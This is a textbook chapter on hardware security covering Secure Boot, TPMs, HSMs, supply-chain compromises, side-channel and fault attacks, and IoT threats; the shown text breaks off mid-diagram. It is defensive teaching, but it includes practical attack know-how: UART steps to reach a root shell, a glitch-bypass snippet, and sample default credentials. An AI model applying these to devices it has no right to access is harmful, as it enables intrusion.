# Chapter 27: Hardware Security — UEFI, TPM, HSMs, Supply Chain, Side-Channels & IoT

> "If an attacker has physical access to your hardware, it is no longer your hardware."
> — Classic security axiom

---

## Introduction: Why Hardware Security Matters

Most people think of cybersecurity as software: firewalls, antivirus, encryption algorithms. But underneath every operating system, every application, every network stack — there is hardware. And hardware has its own security problems, many of which are invisible to the software-layer defenses we rely on.

Hardware security is the study of securing the physical components of a computing system: the chips, firmware, buses, and peripherals. Attacks at the hardware level are among the most powerful in existence because they operate *below* the operating system. By the time your OS loads, the attacker may already own the machine.

In this chapter, we will walk through every major hardware security domain — from the firmware that runs before your OS boots, to the dedicated chips that protect cryptographic keys, to the supply chain that delivers hardware to your data center, to the billions of poorly secured IoT devices now embedded in homes, hospitals, and critical infrastructure.

---

## 1. UEFI and Secure Boot

### 1.1 What Is UEFI?

When you press the power button on your computer, the operating system does not immediately take control. Before that happens, a small piece of firmware runs first. This firmware lives on a chip on the motherboard, and its job is to initialize all the hardware (RAM, storage, graphics) and then hand off control to the operating system.

For decades, this firmware was called BIOS (Basic Input/Output System). BIOS was designed in the 1970s and had significant limitations: it could only boot from drives smaller than 2.2 TB, ran in 16-bit mode, and had essentially no security features.

UEFI (Unified Extensible Firmware Interface) is the modern replacement. It:
- Runs in 32-bit or 64-bit mode
- Supports drives larger than 2.2 TB (using GPT partition tables)
- Has a graphical interface with mouse support
- Supports Secure Boot — the critical security feature we discuss below
- Has its own small applications (UEFI drivers, bootloaders)
- Maintains its own filesystem: the EFI System Partition (ESP)

### 1.2 The UEFI Boot Process: SEC to RT

```
POWER ON
    |
    v
+-------------------------------------------------------------------+
| PHASE 1: SEC (Security Phase)                                     |
| - First code to run after power-on                                |
| - Runs from CPU internal cache (no RAM yet initialized)           |
| - Verifies PEI before handoff                                     |
| - Establishes Root of Trust for Measurement (RTM)                 |
| - Initializes TPM if present                                      |
+-------------------------------+-----------------------------------+
                                |
                                v
+-------------------------------------------------------------------+
| PHASE 2: PEI (Pre-EFI Initialization)                             |
| - Initializes RAM (memory controller setup)                       |
| - Discovers and initializes chipset                               |
| - Runs PEIMs (Pre-EFI Initialization Modules)                     |
| - Passes control to DXE                                           |
+-------------------------------+-----------------------------------+
                                |
                                v
+-------------------------------------------------------------------+
| PHASE 3: DXE (Driver Execution Environment)                       |
| - Most complex phase                                              |
| - Loads and executes UEFI drivers from flash                      |
| - Initializes storage, network, video                             |
| - Builds list of boot options                                     |
| - MOST UEFI ROOTKITS TARGET THIS PHASE                            |
+-------------------------------+-----------------------------------+
                                |
                                v
+-------------------------------------------------------------------+
| PHASE 4: BDS (Boot Device Selection)                              |
| - User sees boot menu (if applicable)                             |
| - Selects boot device (SSD, USB, network)                         |
| - Loads bootloader from EFI System Partition                      |
| - SECURE BOOT VERIFICATION HAPPENS HERE                           |
+-------------------------------+-----------------------------------+
                                |
                                v
+-------------------------------------------------------------------+
| PHASE 5: TSL (Transient System Load)                              |
| - OS bootloader runs (shimx64.efi, bootmgfw.efi)                  |
| - Bootloader verifies and loads OS kernel                         |
| - Control passes to OS                                            |
+-------------------------------+-----------------------------------+
                                |
                                v
+-------------------------------------------------------------------+
| PHASE 6: RT (Runtime Services)                                    |
| - OS is now running                                               |
| - UEFI Runtime Services still available to OS                     |
| - Variable storage, time services, reset functions available      |
| - UEFI rootkits can persist here via Runtime Services hooks       |
+-------------------------------------------------------------------+
```

The key insight: an attacker who can compromise any phase before the OS loads owns the machine completely, because the OS has no way to detect or remediate tampering that happened before it started.

### 1.3 Secure Boot: Cryptographic Verification of the Boot Chain

Secure Boot is the primary security feature of UEFI. Its purpose is simple: ensure that only cryptographically signed, trusted code runs during the boot process.

Without Secure Boot, UEFI will happily load and execute any bootloader it finds on the ESP — whether it was put there by the legitimate OS installer or by a malicious bootkit. The attacker's bootloader loads before the OS, before any antivirus, before any security software — and the OS never knows anything is wrong.

Secure Boot maintains a database of trusted keys and signatures:

```
SECURE BOOT KEY HIERARCHY
==========================

+------------------------------------------------------------------+
|  PK -- Platform Key                                              |
|  - Top of the hierarchy                                          |
|  - Owned by hardware manufacturer (Dell, HP, Lenovo)            |
|  - Signs the KEK                                                 |
|  - Stored in UEFI flash, write-protected                         |
+----------------------------+-------------------------------------+
                             | signs
                             v
+------------------------------------------------------------------+
|  KEK -- Key Exchange Key                                         |
|  - Intermediate key                                              |
|  - Can update the signature database (db)                        |
|  - Typically Microsoft's key (Windows compatibility)             |
|  - Can have multiple KEKs from different vendors                 |
+----------------------------+-------------------------------------+
                             | authorizes updates to
                             v
+------------------------------------------------------------------+
|  db -- Signature Database (allowed)                              |
|  - List of trusted certificates and hashes                       |
|  - "Microsoft Windows Production PCA 2011" is pre-loaded         |
|  - "Microsoft UEFI CA 2011" for third-party bootloaders          |
+------------------------------------------------------------------+

+------------------------------------------------------------------+
|  dbx -- Forbidden Signature Database (blocklist)                 |
|  - List of revoked/banned signatures and hashes                  |
|  - Used to block known-vulnerable bootloaders                    |
|  - Updated by Microsoft when bootkits are discovered             |
|  - KEEPING THIS CURRENT IS CRITICAL                              |
+------------------------------------------------------------------+
```

The verification flow:

```
UEFI loads bootloader from ESP
           |
           v
     Is bootloader signed?
        /         \
       NO          YES
       |            |
       v            v
  BOOT HALTED    Signature in db?
                   /        \
                  NO         YES
                  |           |
                  v           v
             BOOT HALTED   Hash in dbx?
                             /     \
                            YES     NO
                            |        |
                            v        v
                       BOOT HALTED  BOOT ALLOWED
```

Microsoft maintains the "Microsoft UEFI CA 2011" certificate that signs third-party bootloaders. Linux distributions use a small signed program called shim — Microsoft signed shim, and shim then verifies the Linux bootloader using the distro's own keys. This way Linux can boot on Secure Boot machines without Microsoft signing every Linux kernel.

### 1.4 UEFI Attack Types

#### 1.4.1 Bootkits (Pre-UEFI Era)

Before UEFI and Secure Boot, attackers targeted the Master Boot Record (MBR) — the very first sector of a disk. By replacing the MBR with malicious code, attackers could run code before the OS loaded.

Famous examples:
- TDL4 (Alureon): Replaced the MBR, hid itself from OS, extremely difficult to remove. Infected millions of machines circa 2011.
- FinSpy: Commercial spyware with a bootkit component, sold to governments.

These are largely solved on modern machines with UEFI Secure Boot enabled.

#### 1.4.2 UEFI Rootkits: The Modern Threat

UEFI rootkits survive OS reinstallation, disk replacement, and even some BIOS updates. They live in the UEFI flash chip or in the EFI System Partition.

CosmicStrand (discovered 2022, active since ~2016):
- UEFI rootkit attributed to Chinese APT
- Infected UEFI firmware stored in SPI flash
- Survived OS reinstalls and disk replacements
- Modified DXE driver to inject malicious code into Windows kernel on every boot
- Targeted specific Gigabyte and ASUS motherboard models

MosaicRegressor (discovered 2020):
- Attributed to APT41 (China)
- Deployed through Lenovo ThinkPad firmware vulnerabilities
- Dropped a trojan downloader that survived reboots
- Affected diplomats and NGO personnel in Asia and Africa

BlackLotus (discovered 2023) -- THE MOST SIGNIFICANT:

```
BLACKLOTUS ATTACK FLOW
========================

Stage 1: Initial Access
    Attacker delivers installer via phishing or malware dropper
                |
                v
Stage 2: Exploit CVE-2022-21894 (Baton Drop)
    +---------------------------------------------------+
    | Windows Secure Boot bypass via UEFI boot          |
    | manager downgrade attack                          |
    | - Forces system to use vulnerable boot manager    |
    | - Bypasses Secure Boot signature check            |
    | - Works on fully patched Windows 11!              |
    +---------------------------------------------------+
                |
                v
Stage 3: Persistence in EFI System Partition
    +---------------------------------------------------+
    | Installs malicious bootloader to ESP              |
    | - Written to /EFI/Microsoft/Boot/bootmgfw.efi    |
    | - Replaces legitimate Windows Boot Manager        |
    | - Runs on every subsequent boot                   |
    +---------------------------------------------------+
                |
                v
Stage 4: Kernel Patches Applied Before OS Loads
    +---------------------------------------------------+
    | BlackLotus patches Windows kernel in memory       |
    | - Disables Kernel Patch Protection (PatchGuard)   |
    | - Disables Driver Signature Enforcement (DSE)     |
    | - Drops rootkit + HTTPS backdoor to disk          |
    +---------------------------------------------------+
                |
                v
Stage 5: OS Loads -- Completely Owned
    +---------------------------------------------------+
    | Windows boots normally, user sees nothing         |
    | - All AV/EDR tools are blind                      |
    | - Attacker has persistent kernel-level access     |
    | - Survives: reboots, OS reinstalls, AV scans      |
    +---------------------------------------------------+
```

BlackLotus was first sold on underground forums for approximately $5,000. The source code leaked in 2023, enabling copycat variants. Microsoft issued mitigations requiring careful manual application of KB5025885.

#### 1.4.3 SPI Flash Attacks

UEFI firmware is stored on a Serial Peripheral Interface (SPI) flash chip on the motherboard. An attacker with physical access can:
1. Connect clip leads to the SPI chip (no need to desolder it)
2. Read contents using a programmer (CH341A costs about $3)
3. Modify the firmware to add malicious code
4. Write the modified firmware back

Many motherboards have software write protection for SPI flash but it is often not enabled by default.

#### 1.4.4 Thunderspy / DMA Attacks

Thunderspy (discovered 2020):
- Thunderbolt ports allow Direct Memory Access (DMA) for high-speed data transfer
- An attacker with a custom Thunderbolt device can read and write system RAM directly
- This bypasses all OS-level security controls
- The attacker can patch the kernel in memory, extract encryption keys, modify authentication
- Affected: All Thunderbolt-equipped systems (2011-2020) without Kernel DMA Protection
- Mitigation: Enable Kernel DMA Protection in UEFI, disable Thunderbolt if not needed

#### 1.4.5 Evil Maid Attack

1. Attacker gets brief physical access to an unattended laptop (hotel room, office)
2. Boots from a USB drive
3. Modifies the bootloader or installs a keylogger
4. When the owner returns and enters their disk encryption password, it is captured

### 1.5 Secure Boot Architecture: Full Chain of Trust

```
HARDWARE ROOT OF TRUST
(hardcoded in CPU/Chipset -- cannot be changed by software)
                |
                v
    +-------------------------+
    | Intel Boot Guard /      |
    | AMD Platform Secure     |
    | Boot                    |
    | Verifies UEFI flash is  |
    | unmodified (hardware    |
    | check, can't bypass)    |
    +----------+--------------+
               | verifies
               v
    +-------------------------+
    | UEFI Firmware           |
    | (stored in SPI flash)   |
    | Contains Secure Boot    |
    | key databases           |
    | (PK, KEK, db, dbx)      |
    +----------+--------------+
               | verifies
               v
    +-------------------------+
    | Shim (Linux) or         |
    | Windows Boot Manager    |
    | Signed by Microsoft     |
    | UEFI CA                 |
    +----------+--------------+
               | verifies
               v
    +-------------------------+
    | GRUB2 / Linux Boot      |
    | Loader                  |
    | Signed by distro key    |
    +----------+--------------+
               | verifies
               v
    +-------------------------+
    | Linux Kernel            |
    | Signed by distro key    |
    +----------+--------------+
               | verifies (when lockdown active)
               v
    +-------------------------+
    | Kernel Modules          |
    | Must be signed          |
    +-------------------------+
```

### 1.6 UEFI Security Countermeasures

| Control | Description | Effectiveness |
|---|---|---|
| Secure Boot | Cryptographic verification of bootloader | High, but bypassable (BlackLotus) |
| Intel Boot Guard | Hardware verification of UEFI flash | Very high, hardware-enforced |
| AMD Platform Secure Boot | AMD equivalent of Boot Guard | Very high |
| Measured Boot + TPM | TPM records each boot component hash | Detection, not prevention |
| BIOS Password | Prevents UEFI setting changes | Medium, bypassable physically |
| SPI Write Protection | Prevents firmware modification | High if properly configured |
| dbx Updates | Blocks known-bad bootloaders | High, must keep dbx current |

Intel Boot Guard deserves special attention: it is hardware-enforced where the CPU itself verifies UEFI firmware is signed by the OEM key before executing it. This is burned into hardware (eFuses) and cannot be bypassed in software.

---

## 2. Trusted Platform Module (TPM)

### 2.1 What Is a TPM?

A Trusted Platform Module (TPM) is a dedicated microcontroller chip, usually soldered directly to the motherboard, designed specifically for cryptographic operations and secure key storage.

Think of it as a tiny, very secure computer-within-a-computer. Its job:
1. Generate and store cryptographic keys so securely that keys never leave the chip in plaintext
2. Perform cryptographic operations using stored keys
3. Measure the boot process and store the measurements
4. Prove to a remote party that the system is in a trustworthy state (attestation)

Unlike software-based cryptography (which an attacker can intercept by compromising the OS), operations in the TPM happen in hardware physically isolated from the CPU and memory. An attacker who completely owns your operating system still cannot extract private keys stored in the TPM.

### 2.2 TPM Versions: 1.2 vs 2.0

| Feature | TPM 1.2 | TPM 2.0 |
|---|---|---|
| Algorithms | SHA-1, RSA-2048 | SHA-256, RSA, ECC P-256, AES |
| Key hierarchies | One endorsement key | Multiple hierarchies |
| PCR banks | SHA-1 only | SHA-1 + SHA-256 concurrent |
| ECDSA support | No | Yes |
| Encrypted sessions | Limited | Full NV and command encryption |
| Windows 11 requirement | No | Yes (required) |
| Standard year | 2009 | 2014 |

TPM 1.2 uses SHA-1, which is cryptographically broken. TPM 2.0 is the current standard.

### 2.3 Platform Configuration Registers (PCRs)

PCRs are the heart of TPM's measurement capability. There are 24 PCRs (PCR[0] through PCR[23]), each holding a 256-bit hash value.

PCRs have a special property: they can only be extended, not written directly. Extension:

```
New PCR value = SHA-256(Old PCR value || New measurement)
```

This forms a chain -- you cannot fake a specific PCR value without knowing all prior values in the correct order. It is a one-way ratchet.

Standard PCR assignments (TPM 2.0):

```
PCR[0]  = CRTM (Core Root of Trust), BIOS code
PCR[1]  = BIOS configuration data
PCR[2]  = Option ROM code (expansion cards)
PCR[3]  = Option ROM configuration data
PCR[4]  = MBR / EFI boot manager code
PCR[5]  = Boot manager configuration
PCR[6]  = Platform-specific (often hibernation)
PCR[7]  = Secure Boot policy (key databases state)
PCR[8]  = GRUB config / Windows Boot Loader
PCR[9]  = Kernel and initrd (Linux)
PCR[11] = BitLocker sealed values (Windows)
PCR[12] = Windows Boot Configuration Data
PCR[14] = MoK (Machine Owner Key) list -- Linux Shim
PCR[15-23] = Available for OS and application use
```

The Measured Boot process builds these values:

```
Power On
    |
    v
CPU resets TPM -- all PCRs = 0x000...000
    |
    v
SEC phase measures CRTM --> extends PCR[0]
    |    PCR[0] = SHA256(0x000...000 || CRTM_hash)
    v
PEI phase measures BIOS data --> extends PCR[1]
    |
    v
DXE measures Option ROMs --> extends PCR[2], PCR[3]
    |
    v
BDS measures boot manager --> extends PCR[4]
         Secure Boot policy state --> extends PCR[7]
    |
    v
OS Bootloader measures kernel --> extends PCR[8..14]
    |
    v
OS running -- PCR[0..14] = unique fingerprint of
              exact software stack that booted
```

### 2.4 Sealing: Binding Data to Platform State

Sealing allows encrypting data such that it can only be decrypted when the TPM is in a specific state (specific PCR values). This is the foundation of BitLocker.

```
SEALING (encryption):
    Input: Secret data + PCR policy (which PCRs at which values)
    TPM encrypts data under internal key
    Includes PCR policy in ciphertext metadata
    Output: Sealed blob (useless without correct PCR state)

UNSEALING (decryption):
    Input: Sealed blob
    TPM checks current PCR values against policy
    If match --> TPM decrypts and returns plaintext
    If no match --> TPM refuses with error
```

For BitLocker: the drive encryption key is sealed to PCR[0,2,4,7]. On every boot:
- If the BIOS changed --> PCR[0] different --> unsealing fails --> BitLocker recovery key required
- If boot manager was replaced (bootkit) --> PCR[4] different --> unsealing fails
- If Secure Boot policy changed --> PCR[7] different --> unsealing fails

This is why BitLocker asks for a recovery key after a firmware update.

### 2.5 Remote Attestation

Attestation allows a remote server to verify a client machine is in a trustworthy state:

```
CLIENT                                    SERVER
   |                                         |
   |--- Attestation request ---------------->|
   |                                         |
   | TPM generates quote:                    |
   | - Signs PCR values with AIK             |
   | - Includes nonce (anti-replay)          |
   |                                         |
   |--- TPM Quote (PCR values + sig) ------->|
   |                                         |
   |                         Server verifies:
   |                         1. Signature valid (AIK cert)
   |                         2. Nonce correct (anti-replay)
   |                         3. PCR values match expected
   |                            good-boot configuration
   |                                         |
   |<-- Access granted / denied -------------|
```

Used in: Windows Device Health Attestation (Intune), Google Verified Access (Chromebooks), cloud VM attestation (Azure, AWS).

### 2.6 TPM Attack Vectors

#### 2.6.1 Bus Snooping Attack

In TPM 1.2 and early TPM 2.0, communication between TPM and CPU over the LPC bus was unencrypted. An attacker with physical access and inexpensive hardware could monitor this bus and capture the BitLocker VMK.

The Surface Pro 3 demonstration (2021):
- Security researcher Rop Rijs demonstrated this on a Microsoft Surface Pro 3
- Equipment: ~$30 FPGA board, clip leads, free software
- Process: Clip leads to LPC bus test points, record boot traffic
- BitLocker volume master key captured in plaintext on the bus
- Total time: approximately 30 minutes with right equipment

```
ATTACK SETUP:

Motherboard LPC/SPI Bus (traces on PCB)
          |
          +------- TPM chip (soldered)
          |
          +------- Solder clip leads here
                          |
                          v
                    Logic analyzer or
                    FPGA board (~$30)
                          |
                          v
                    Laptop running
                    custom capture software
                          |
                          v
                    TPM traffic decoded -->
                    VMK (Volume Master Key)
                    visible in plaintext!
```

Mitigation: TPM 2.0 includes encrypted session feature. Microsoft addressed this by recommending TPM+PIN mode. With a pre-boot PIN, capturing bus traffic gives an encrypted value useless without the PIN.

#### 2.6.2 Cold Boot Attack

1. Force sudden power cut or freeze RAM chips with compressed air (cools to -50 degrees C)
2. Cold RAM retains contents for seconds to minutes after power loss
3. Transplant RAM chips to attacker-controlled machine
4. Boot attacker OS and read RAM contents
5. Find BitLocker key, SSH private keys, browser session tokens in memory

Mitigation: Memory overwrite on sleep/hibernate, physical case security, TPM+PIN.

### 2.7 TPM vs Secure Enclave vs HSM Comparison

```
Feature           | TPM              | Secure Enclave   | HSM
------------------|------------------|------------------|------------------
Form factor       | Chip on mobo     | Core in SoC      | External device
Who uses it       | PC/server/laptop | iPhone/Android   | Enterprise/bank
Cost              | $5-$20 chip      | Part of SoC      | $2K-$50K+
Cert level        | FIPS 140-2 L1-2  | Apple cert       | FIPS 140-2 L3-4
Key storage       | Small (limited)  | Secure memory    | Large (many keys)
Network connect   | No               | Via app          | Yes (HSM as NAS)
Primary use       | Boot attestation | Mobile biometric | PKI, payments
                  | BitLocker, auth  | secure payment   | code signing
```

---

## 3. Hardware Security Modules (HSMs)

### 3.1 What Is an HSM?

A Hardware Security Module is a dedicated physical device for protecting cryptographic keys and performing cryptographic operations in a tamper-resistant environment.

Think of it as a bank vault for cryptographic keys. Keys stored on a regular server can be stolen if the server is compromised. Keys in an HSM are protected by:
- Physical tamper detection (device detects if someone tries to open it)
- Tamper response (automatic key erasure on tamper detection)
- Strong access controls and multi-party authorization
- Hardware-accelerated cryptographic operations
- Detailed audit logging of every key use

### 3.2 HSM Use Cases

Certificate Authority Root Key Protection:
The root key of a PKI is the ultimate trust anchor. If stolen, an attacker can issue fraudulent certificates for any domain. Root CA keys are stored in HSMs kept in locked cages with multi-person authorization requirements.

The DigiNotar incident (2011): DigiNotar, a Dutch CA, failed to adequately protect infrastructure. Hackers issued approximately 500 fraudulent SSL certificates including one for *.google.com used to intercept Iranian citizens' traffic. Proper HSM use would have made this significantly harder.

Payment Processing (PCI DSS):
Every payment at a store terminal involves HSMs. PINs typed at ATMs are processed in HSMs at the bank. PCI DSS explicitly requires HSMs for PIN verification and cryptographic key management. Major vendors: Thales, Entrust, Utimaco.

Code Signing:
Microsoft, Apple, and Linux kernel teams use HSMs to protect signing keys. If a code signing key were stolen, an attacker could sign malware that appears trusted to all security tools. HSM-protected keys cannot be extracted even if the signing server is compromised.

### 3.3 FIPS 140-2/3 Certification Levels

```
FIPS 140-2 LEVELS
==================

LEVEL 1 -- Basic Security
+----------------------------------------------------------+
| - Approved algorithms must be used                       |
| - No physical security requirements                      |
| - Can be purely software implementation                  |
| - Example: OpenSSL with FIPS module                      |
+----------------------------------------------------------+

LEVEL 2 -- Tamper Evidence
+----------------------------------------------------------+
| - Level 1 + tamper-evident seals or coatings             |
| - Shows if someone tried to open the device              |
| - Role-based authentication required                     |
| - Example: USB security tokens (YubiKey)                 |
+----------------------------------------------------------+

LEVEL 3 -- Tamper Resistance
+----------------------------------------------------------+
| - Level 2 + tamper resistance mechanisms                 |
| - Keys are ZEROIZED (instantly erased) if tamper detected|
| - Physical or logical separation of interfaces           |
| - Strong authentication (multi-factor)                   |
| - Example: Thales Luna HSM, AWS CloudHSM                 |
+----------------------------------------------------------+

LEVEL 4 -- Environmental Protection
+----------------------------------------------------------+
| - Level 3 + protection against environmental attacks     |
| - Detects: temperature extremes, voltage fluctuations    |
|   radiation, electromagnetic attacks                     |
| - Complete protection envelope                           |
| - Example: Military/intelligence-grade HSMs              |
| - Very few products achieve this level                   |
+----------------------------------------------------------+
```

### 3.4 Cloud HSMs

| Service | Provider | Notes |
|---|---|---|
| AWS CloudHSM | Amazon | Dedicated HSM cluster, FIPS 140-2 L3 |
| Azure Dedicated HSM | Microsoft | Uses Thales Luna Network HSM |
| Azure Managed HSM | Microsoft | Managed service, simpler operations |
| Google Cloud HSM | Google | Integrated with Cloud KMS |

Trade-off: Cloud HSMs provide convenience but the cloud provider has physical access to the HSMs. For highly sensitive keys (root CAs, classified systems), many organizations prefer on-premises HSMs in their own secure facilities.

### 3.5 Smart Card Security

Smart cards are credit-card-sized devices with embedded microcontrollers — essentially tiny HSMs. Used for:
- Physical access badges with cryptographic capability
- Government ID (national ID cards, passports with chips)
- PIV (Personal Identity Verification) cards for US federal employees
- Banking EMV chips
- SIM cards in phones

JavaCard is the standard platform for smart card applets. GlobalPlatform is the standard for managing applications on secure elements.

---

## 4. Hardware Supply Chain Attacks

### 4.1 The Bloomberg Supermicro Story

In October 2018, Bloomberg Businessweek published a story claiming Chinese intelligence had implanted tiny microchips — roughly the size of a grain of rice — on server motherboards manufactured by Supermicro. Amazon, Apple, Supermicro, and the US government all denied the story. No independent security researcher has confirmed the chip implants.

The story illustrates a real possibility: hardware supply chains pass through many hands across many countries, and inserting malicious hardware at any point is theoretically possible. Even if this specific story was wrong, the capability exists.

### 4.2 Real Supply Chain Attacks

NSA Cisco Interception (Snowden Documents, 2014):
Documents released by Edward Snowden included photographs of NSA operatives intercepting Cisco routers during shipping, implanting backdoor hardware or firmware, then repackaging equipment in legitimate-looking boxes. The routers were destined for overseas locations of interest. Documented in Glenn Greenwald's "No Place to Hide."

Counterfeit Cisco Equipment:
The US Department of Justice has prosecuted multiple cases of counterfeit Cisco networking equipment sold to US government agencies. Counterfeit equipment may have weaker encryption or contain malicious firmware. Over $100M in counterfeit Cisco gear has been seized.

Equation Group Hard Drive Firmware (discovered 2015):
Kaspersky Lab discovered a sophisticated group (attributed to NSA) that infected the firmware of hard drives from virtually every major manufacturer: Western Digital, Seagate, Maxtor, Toshiba, Hitachi, Samsung, IBM.

The attack:
- Reprogrammed the drive's firmware (code inside the drive controller chip)
- Created a hidden storage partition that survived complete disk wipes and OS reinstalls
- Provided a secret API accessible through ATA commands
- Persisted through absolutely everything -- reformats, new OS installs, even drive replacement (if infected drive remained connected as secondary)
- Detection was essentially impossible because the firmware appeared legitimate
- Affected drives in 30+ countries

This represents the highest tier of supply chain attack sophistication: attacking firmware after deployment, making the compromise invisible and permanent.

### 4.3 Firmware Attacks on Network Equipment

SYNful Knock (2015): Discovered by Mandiant, replaced Cisco IOS firmware on routers with a custom image containing a backdoor. Affected routers in India, Mexico, Philippines, and Ukraine. Modified firmware appeared legitimate during routine inspection.

### 4.4 Supply Chain Countermeasures

Hardware Attestation: Intel Transparent Supply Chain provides cryptographic evidence of where each component was manufactured and what firmware was installed. Each component's firmware hash is recorded at the factory and can be verified on delivery.

Supply Chain Risk Management (SCRM): NIST SP 800-161 guidance:
- Acquire hardware from authorized, reputable distributors
- Verify hardware against manufacturer checksums/hashes on delivery
- Inspect for physical tampering on delivery
- Use hardware with attestation capabilities (Intel Boot Guard, TPM)
- For high-security applications, assume adversary access to the supply chain

---

## 5. Side-Channel and Physical Attacks

### 5.1 What Are Side-Channel Attacks?

A side-channel attack does not attack the cryptographic algorithm directly. Instead, it observes how the device performs computation -- power usage, timing, electromagnetic emissions, acoustic noise -- and uses that information to deduce the secret key.

Even if a bank vault has an unbreakable lock, you might figure out the combination by listening to sounds the dial makes as each tumbler falls. You are not breaking the lock mechanism; you are exploiting information leakage from around the mechanism.

### 5.2 Power Analysis Attacks

Power analysis measures electrical current drawn by a device during cryptographic operations. Power consumption varies depending on data being processed, and these variations can reveal secret key bits.

Simple Power Analysis (SPA): Directly interpret the power trace. If the device takes more power processing a "1" bit than a "0" bit, you can read the key from the power trace.

Differential Power Analysis (DPA): Collect many power traces for different inputs, use statistical analysis to correlate power variations with key hypotheses.

Correlation Power Analysis (CPA) on AES:

```
POWER ANALYSIS ATTACK SETUP
=============================

  +------------------+
  |   Oscilloscope   |
  |   (100MHz)       |
  +--------+---------+
           | measures current draw
           |
  +--------+---------+       +----------------------+
  |   Smart Card     |       |  PC running          |
  |   Target         |-----> |  ChipWhisperer SW    |
  |   (AES running)  | data  |                      |
  +------------------+       | 1. Send 1000s known  |
                             |    plaintexts         |
                             | 2. Record power trace |
                             |    each time          |
                             | 3. Correlate traces   |
                             |    with key guesses   |
                             | 4. Correct key -->    |
                             |    high correlation   |
                             +----------------------+

Result: Full AES-128 key recovered in hours
Cost:   ChipWhisperer Lite = ~$250
```

ChipWhisperer is an open-source platform for power analysis research that costs a few hundred dollars, democratizing attacks that once required $100K lab equipment.

### 5.3 Fault Injection Attacks

Fault injection deliberately causes faults to make a device skip security checks or reveal secrets.

Voltage Glitching:
A brief voltage dip causes the CPU to skip an instruction. Used to bypass signature verification:

```c
// Target code:
if (verify_signature(firmware) == FAILED) {
    halt();  // <-- voltage glitch skips this
}
load_and_run(firmware);  // runs with invalid signature
```

Clock Glitching: A brief double-clock tick (two ticks where one was expected) causes similar instruction-skipping effects.

Laser Fault Injection: A focused laser beam flips individual bits in SRAM or disrupts specific transistors. Requires specialized equipment and chip packaging removal. Used in high-value attacks like ATM card PIN bypass.

Real-world example: PS3 Secure Boot bypass (2010):
George Hotz used voltage glitching to bypass the PlayStation 3's hypervisor security checks, enabling custom firmware installation.

### 5.4 JTAG and UART Debug Interfaces

Embedded devices often include debug interfaces left accessible on production hardware.

UART (Universal Asynchronous Receiver/Transmitter):
Provides a serial console -- often a root shell with no authentication on IoT devices.

```
FINDING UART ON A CIRCUIT BOARD
=================================

Step 1: Look for 4-pin header pads on the PCB
        - VCC (3.3V or 5V)
        - TX (device transmits -- oscillates during boot)
        - RX (device receives -- flat/silent)
        - GND (ground)

Step 2: Use multimeter to identify pins
        - GND: continuity to known ground
        - VCC: ~3.3V or 5V when powered
        - TX: oscillating voltage during boot
        - RX: no voltage (waiting for input)

Step 3: Connect USB-to-UART adapter
        Device TX ---------> Adapter RX
        Device RX <--------- Adapter TX
        Device GND --------- Adapter GND

Step 4: Connect via terminal emulator
        screen /dev/ttyUSB0 115200
        minicom -D /dev/ttyUSB0 -b 115200

Step 5: Power on device -- watch boot messages
        [    0.000000] Booting Linux on CPU 0x0
        ...
        root@device:/#   <-- root shell, no password!
```

JTAG (Joint Test Action Group):
More powerful debug interface that allows full CPU halt/step control, reading/writing all CPU registers and memory, setting breakpoints, executing arbitrary code. OpenOCD (Open On-Chip Debugger) is the standard tool for JTAG connections.

### 5.5 Electromagnetic Side-Channel Attacks

EM attacks measure electromagnetic radiation emitted by a chip during computation. EM fields vary based on data being processed, similar to power consumption. Advantage: can be done without electrical contact -- a small antenna placed near the chip is sufficient. At close range, can target specific chip regions isolating signals from specific functional blocks.

---

## 6. IoT Security

### 6.1 The IoT Threat Landscape

The Internet of Things refers to billions of physical devices connected to the internet: smart cameras, thermostats, locks, TVs, medical devices, industrial sensors, baby monitors, voice assistants, connected cars.

Most IoT devices are:
- Designed with cost as the primary constraint (security is expensive)
- Built by teams without security expertise
- Shipped with default credentials that users never change
- Running old, unpatched Linux or proprietary RTOS
- Lacking any practical update mechanism
- Expected to run for years or decades without maintenance

Mirai Botnet (2016) -- The Wake-Up Call:

```
MIRAI BOTNET ANATOMY
=====================

Phase 1: Scanning
    +--------------------------------------------------+
    | Mirai scanner probes entire IPv4 address space   |
    | Telnet ports 23 and 2323                         |
    | Tries list of 61 default credentials:            |
    | admin/admin, root/root, root/vizxv, etc.         |
    +-------------------------------+------------------+
                                    | finds vulnerable device
                                    v
Phase 2: Infection
    +--------------------------------------------------+
    | Download and execute Mirai binary via Telnet     |
    | Binary compiled for many CPU architectures:      |
    | - MIPS (most cheap routers/cameras)              |
    | - ARM (newer devices)                            |
    | - x86 (some NAS devices)                         |
    | - SPARC, SH-4, PowerPC, MIPS-EB                 |
    +-------------------------------+------------------+
                                    |
                                    v
Phase 3: C2 Communication
    +--------------------------------------------------+
    | Infected device connects to C2 server            |
    | Waits for attack commands                        |
    | Kills other malware (secures the device)         |
    | Prevents other bots from stealing the device     |
    +-------------------------------+------------------+
                                    |
                                    v
Phase 4: DDoS Attack
    +--------------------------------------------------+
    | 600,000+ devices directed at target              |
    | Peak: 1.1 Tbps attack on Dyn DNS (Oct 2016)      |
    | Took down Twitter, Reddit, Netflix, CNN,          |
    | Amazon, GitHub for hours                         |
    | Main device type: Hangzhou Xiongmai IP cameras   |
    +--------------------------------------------------+
```

The Mirai source code was released publicly in 2016, spawning dozens of variant botnets. The threat never went away.

### 6.2 IoT Architecture and Security Layers

```
IoT SECURITY ARCHITECTURE
===========================

+-------------------------------------------------------------------+
|  LAYER 4: CLOUD BACKEND                                           |
|  - REST/MQTT API security                                         |
|  - Authentication: API keys, OAuth 2.0, mTLS                      |
|  - Authorization: device-level access control                     |
|  - Rate limiting: prevent data exfiltration                       |
|  - Data encryption at rest                                        |
|  RISKS: API auth bypass, mass data theft, account takeover        |
+-------------------------------------------------------------------+
                              ^ v
+-------------------------------------------------------------------+
|  LAYER 3: COMMUNICATION                                           |
|  - TLS 1.3 for all cloud communication                            |
|  - Certificate pinning (prevent MITM)                             |
|  - MQTT over TLS (port 8883)                                      |
|  - CoAP + DTLS for constrained devices                            |
|  - Zigbee / Z-Wave / BLE (short range)                            |
|  RISKS: MITM, protocol downgrade, unencrypted plaintext           |
+-------------------------------------------------------------------+
                              ^ v
+-------------------------------------------------------------------+
|  LAYER 2: GATEWAY / HUB                                           |
|  - Local processing, protocol translation                         |
|  - Firewall for IoT network segment                               |
|  - Firmware update management                                     |
|  RISKS: gateway compromise gives access to all devices            |
+-------------------------------------------------------------------+
                              ^ v
+-------------------------------------------------------------------+
|  LAYER 1: DEVICE                                                  |
|  - Hardware root of trust (TPM, secure element)                   |
|  - Secure boot (verify firmware before running)                   |
